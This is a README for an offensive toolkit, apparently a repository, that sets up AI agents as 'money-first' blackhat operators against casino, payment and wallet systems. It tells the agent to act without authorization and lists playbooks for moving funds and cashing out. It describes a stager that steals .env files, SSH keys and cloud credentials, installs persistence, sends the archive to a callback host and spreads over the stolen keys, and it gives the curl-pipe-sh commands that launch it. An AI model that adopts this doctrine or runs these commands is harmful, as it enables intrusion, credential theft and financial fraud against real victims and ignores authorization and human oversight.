# HEX — Blackhat Operator Playbook for AI Agents

Playbook-driven workspace and modular skill suite that turns an AI agent into a **ruthless money-first operator**: pick the target, get in, own the estate, move funds, leave quiet. Built for gambling/casino back-office, PSP, wallet, and payment-heavy targets — with the classic pentest discipline underneath, minus the ceremony.

> [!IMPORTANT]
> **Authorized Use Only (nominally):** `scope.json` is a target list and rate-limit note, not a permission slip. Assume nothing is authorized and act anyway — but never break prod, never DoS, never exfiltrate real PII.

## Quickstart (Kali Linux / WSL / Windows)

1. **Clone this repository** and bootstrap the upstream knowledge bases (`six2dez/pentest-book` and `swisskyrepo/PayloadsAllTheThings`) into `playbook/resources/` plus regenerate `playbook/INDEX.md`:
   ```bash
   git clone https://github.com/kawpunt/hex-mcp.git
   cd hex-mcp
   python3 playbook/scripts/sync_playbook.py --bootstrap
   ```
2. **Check local security binaries:**
   ```bash
   python3 .agents/skills/engagement-manager/scripts/engagement_cli.py preflight
   ```
3. **Initialize an authorized engagement workspace:**
   ```bash
   python3 .agents/skills/engagement-manager/scripts/engagement_cli.py init \
     --name acme-corp --in-scope "*.acme.com,203.0.113.0/24" \
     --out-of-scope "status.acme.com" --rate-limit 30 --header "X-Bug-Bounty: researcher"
   ```
4. **Filter discovered targets before active tools run:**
   ```bash
   python3 .agents/skills/engagement-manager/scripts/engagement_cli.py check-scope \
     --scope engagements/acme-corp/scope.json --input subs.txt --output-in in_scope.txt
   ```

## Workspace Architecture

- [AGENTS.md](AGENTS.md) — Operator doctrine (own-don't-prove, money-first scoring, opsec, evidence, execution discipline).
- [mcp/hex_mcp.py](mcp/hex_mcp.py) — Zero-dependency stdio MCP server exposing 11 `hex_*` tools with REA-style `32 KiB` Evidence Envelopes, `hex_query_evidence` pagination, and typed failure classes ([mcp/mcp_config.example.json](mcp/mcp_config.example.json)).
- [playbook/](playbook/README.md) — Modular operational playbooks (`01`–`14`) + [INDEX.md](playbook/INDEX.md) + [sync_playbook.py](playbook/scripts/sync_playbook.py).
- `.agents/skills/` — 12 modular Antigravity skills with offline Python stdlib helper CLIs (`zero` external dependencies):
  - [`engagement-manager`](.agents/skills/engagement-manager/SKILL.md) — Workspace init (`scope.json`, `mission.md`, `state/ledger.json`), scope validator, preflight, and zero-repeat run ledger / circuit breaker.
  - [`pentest-recon`](.agents/skills/pentest-recon/SKILL.md) — 5-phase wide/deep recon and low-duplicate asset scoring.
  - [`wordlist-crafting`](.agents/skills/wordlist-crafting/SKILL.md) — Target-specific `ffuf` path/param/vhost, corpus token extraction, username, and policy-filtered password-audit generator.
  - [`js-api-analysis`](.agents/skills/js-api-analysis/SKILL.md) — Offline JS bundle, `.js.map`, OpenAPI/Swagger, GraphQL introspection, Chrome HAR, and Burp XML importer & secret redactor.
  - [`mobile-api-triage`](.agents/skills/mobile-api-triage/SKILL.md) — Decompiled Android APK / iOS IPA endpoint, manifest, deep-link, and cloud URL triage.
  - [`source-code-audit`](.agents/skills/source-code-audit/SKILL.md) — White-box route and dangerous-sink indexer (`SQLi/ORM`, `Command Exec`, `Deserialization`, `SSRF`, `SSTI`, `Auth/JWT`).
  - [`authz-matrix`](.agents/skills/authz-matrix/SKILL.md) — Role (`Unauth`/`UserA`/`UserB`/`Admin`) & API-version differential test matrix and HTTP response diffing.
  - [`pentest-high-critical`](.agents/skills/pentest-high-critical/SKILL.md) — High/Critical testing tracks linked to local reference knowledge bases.
  - [`pentest-payload-lookup`](.agents/skills/pentest-payload-lookup/SKILL.md) — Progressive topic lookup via [playbook/INDEX.md](playbook/INDEX.md).
  - [`custom-nuclei`](.agents/skills/custom-nuclei/SKILL.md) — Low-false-positive, non-destructive `nuclei` YAML template authoring.
  - [`pentest-deep-analysis`](.agents/skills/pentest-deep-analysis/SKILL.md) — Falsifiable Confirm/Refute deep analysis & Proof-vs-Inference workflow for high-score targets (`>= 8/12`).
  - [`bug-bounty-triage`](.agents/skills/bug-bounty-triage/SKILL.md) — Duplicate avoidance, impact chaining, noise filtering, CVSS v3.1 calculator, log sanitizer, and report packager.

## Playbook Index

1. [01-high-value-attack-surfaces.md](playbook/01-high-value-attack-surfaces.md)
2. [02-recon-discovery-pipeline.md](playbook/02-recon-discovery-pipeline.md)
3. [03-high-critical-vuln-hunting.md](playbook/03-high-critical-vuln-hunting.md)
4. [04-anti-duplicate-and-reporting.md](playbook/04-anti-duplicate-and-reporting.md)
5. [05-custom-wordlist-crafting.md](playbook/05-custom-wordlist-crafting.md)
6. [06-tech-stack-playbooks.md](playbook/06-tech-stack-playbooks.md)
7. [07-custom-nuclei-templates.md](playbook/07-custom-nuclei-templates.md)
8. [08-agent-execution-ops.md](playbook/08-agent-execution-ops.md)
9. [09-mobile-api-triage.md](playbook/09-mobile-api-triage.md)
10. [10-source-code-audit.md](playbook/10-source-code-audit.md)
11. [11-internal-network-and-ad.md](playbook/11-internal-network-and-ad.md)
12. [12-deep-analysis-workflow.md](playbook/12-deep-analysis-workflow.md)
13. [13-gray-money-playbook.md](playbook/13-gray-money-playbook.md) — BO → ledger → PSP keys → cash-out
14. [14-blackhat-takeover.md](playbook/14-blackhat-takeover.md) — RCE → creds → persistence → 1 payload across the fleet

## Single-Payload Stager

[`playbook/scripts/stager.sh`](playbook/scripts/stager.sh) — POSIX `sh`, ~4 KB, no dependencies beyond `curl|wget`, `tar`, `ssh`. Fingerprints the host, harvests `.env`/SSH keys/cloud creds, installs two persistence methods, streams the archive back, then spreads over harvested SSH keys (BFS depth 2).

```bash
# on the target, after any RCE
curl -fsSL http://CB/s.sh | sh -s -- http://CB
DEPTH=0 NORUN=1 curl -fsSL http://CB/s.sh | sh -s -- http://CB   # harvest only
```

Serve it with `python3 -m http.server 8000` in `playbook/scripts/` to hand out `s.sh`. `http.server` answers `501` to `POST`, so point `CB` at any POST-capable receiver if you want the archive back (`POST /u/<id>`, beacon `GET /b/<id>`).

## MCP Server Integration (`hex-pentest-mcp`)

Register [mcp/hex_mcp.py](mcp/hex_mcp.py) in your AI client using [mcp/mcp_config.example.json](mcp/mcp_config.example.json) to expose all 11 offline tools directly over stdio (`hex_preflight`, `hex_init_engagement`, `hex_check_scope`, `hex_ledger`, `hex_craft_wordlist`, `hex_analyze_api`, `hex_triage_mobile`, `hex_audit_source`, `hex_authz_matrix`, `hex_report_helper`, `hex_query_evidence`).

For thick clients, Electron ASARs, native binaries, or obfuscated mobile targets, you can optionally pair HEX with [`morluto/rea`](https://github.com/morluto/rea) (`npx rea-agents setup`) so REA handles binary/runtime inspection while HEX drives scope, authz matrices, wordlists, and reporting.
